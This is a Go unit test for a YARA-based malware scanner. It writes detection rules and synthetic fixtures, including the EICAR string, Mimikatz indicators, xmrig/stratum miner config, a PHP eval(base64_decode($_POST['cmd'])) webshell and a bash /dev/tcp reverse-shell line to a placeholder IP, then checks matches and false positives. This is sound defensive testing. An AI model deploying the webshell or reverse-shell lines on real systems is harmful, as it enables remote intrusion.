package agent

import (
	"os"
	"path/filepath"
	"testing"
)

// TestAtomicYara_PureGoDetectionSuite validates Xcloak's zero-CGO pure-Go YARA
// scanner against synthetic Atomic Red Team / malware indicator files and
// benign developer/system baselines (asserting 0% false positives).
func TestAtomicYara_PureGoDetectionSuite(t *testing.T) {
	dir := t.TempDir()

	rulesPath := filepath.Join(dir, "atomic_rules.yar")
	rulesSrc := `
rule Atomic_EICAR_Standard_Test {
  meta:
    mitre = "T1027"
    severity = "high"
    description = "Standard EICAR anti-malware test file"
  strings:
    $eicar = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
  condition:
    $eicar
}

rule Atomic_T1003_Mimikatz_Indicators {
  meta:
    mitre = "T1003.001"
    severity = "critical"
    description = "Mimikatz credential dumper strings"
  strings:
    $a = "sekurlsa::logonpasswords" nocase
    $b = "gentilkiwi" nocase
    $c = "lsadump::dcsync" nocase
  condition:
    2 of them
}

rule Atomic_T1505_PHP_Webshell {
  meta:
    mitre = "T1505.003"
    severity = "critical"
    description = "Obfuscated PHP webshell indicator"
  strings:
    $php = "<?php" nocase
    $eval = "eval(base64_decode(" nocase
  condition:
    all of them
}

rule Atomic_T1059_Linux_Reverse_Shell {
  meta:
    mitre = "T1059.004"
    severity = "critical"
    description = "Bash /dev/tcp reverse shell stager"
  strings:
    $rev = "bash -i >& /dev/tcp/" nocase
  condition:
    $rev
}

rule Atomic_T1496_Cryptominer_Stratum {
  meta:
    mitre = "T1496"
    severity = "high"
    description = "Stratum cryptominer configuration/binary strings"
  strings:
    $s1 = "stratum+tcp://" nocase
    $s2 = "xmrig" nocase
  condition:
    all of them
}
`
	if err := os.WriteFile(rulesPath, []byte(rulesSrc), 0644); err != nil {
		t.Fatal(err)
	}

	cases := []struct {
		name         string
		filename     string
		content      string
		expectRule   string // empty = benign control (must produce 0 matches)
		expectSev    string
	}{
		{
			name:       "EICAR_Test_File",
			filename:   "eicar.com.txt",
			content:    `X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*`,
			expectRule: "Atomic_EICAR_Standard_Test",
			expectSev:  "high",
		},
		{
			name:       "T1003.001_Mimikatz_Fixture",
			filename:   "mimi_fixture.txt",
			content:    "gentilkiwi research module\nsekurlsa::logonpasswords\n",
			expectRule: "Atomic_T1003_Mimikatz_Indicators",
			expectSev:  "critical",
		},
		{
			name:       "T1505.003_PHP_Webshell_Fixture",
			filename:   "shell_fixture.php.txt",
			content:    "<?php @eval(base64_decode($_POST['cmd'])); ?>",
			expectRule: "Atomic_T1505_PHP_Webshell",
			expectSev:  "critical",
		},
		{
			name:       "T1059.004_Reverse_Shell_Fixture",
			filename:   "rev_fixture.sh.txt",
			content:    "#!/bin/bash\nbash -i >& /dev/tcp/198.51.100.10/4444 0>&1\n",
			expectRule: "Atomic_T1059_Linux_Reverse_Shell",
			expectSev:  "critical",
		},
		{
			name:       "T1496_Cryptominer_Fixture",
			filename:   "miner_config.json",
			content:    `{"worker":"xmrig-01","url":"stratum+tcp://pool.example.invalid:3333"}`,
			expectRule: "Atomic_T1496_Cryptominer_Stratum",
			expectSev:  "high",
		},
		{
			name:       "Benign_Go_Source",
			filename:   "server.go",
			content:    "package main\nimport \"net/http\"\nfunc main() { _ = http.ListenAndServe(\":8080\", nil) }\n",
			expectRule: "",
		},
		{
			name:       "Benign_JSON_Config",
			filename:   "config.json",
			content:    `{"service":"xcloak-agent","mode":"active","tls":true}`,
			expectRule: "",
		},
		{
			name:       "Benign_Partial_Single_Keyword_No_FP",
			filename:   "docs.md",
			content:    "Security notes mentioning xmrig without any stratum mining pool URI.",
			expectRule: "",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			samplePath := filepath.Join(dir, tc.filename)
			if err := os.WriteFile(samplePath, []byte(tc.content), 0644); err != nil {
				t.Fatal(err)
			}

			matches := runYaraPureGo(1, []string{rulesPath}, samplePath, false)
			if tc.expectRule == "" {
				if len(matches) != 0 {
					t.Fatalf("false positive on benign file %s: %+v", tc.filename, matches)
				}
				return
			}

			if len(matches) == 0 {
				t.Fatalf("missed expected YARA rule %s on %s", tc.expectRule, tc.filename)
			}
			found := false
			for _, m := range matches {
				if m.RuleName == tc.expectRule {
					found = true
					if tc.expectSev != "" && m.Severity != tc.expectSev {
						t.Errorf("rule %s severity = %q, want %q", m.RuleName, m.Severity, tc.expectSev)
					}
					if m.FileHash == "" {
						t.Errorf("rule %s missing SHA-256 FileHash", m.RuleName)
					}
				}
			}
			if !found {
				t.Fatalf("expected rule %s not in matches: %+v", tc.expectRule, matches)
			}
		})
	}
}
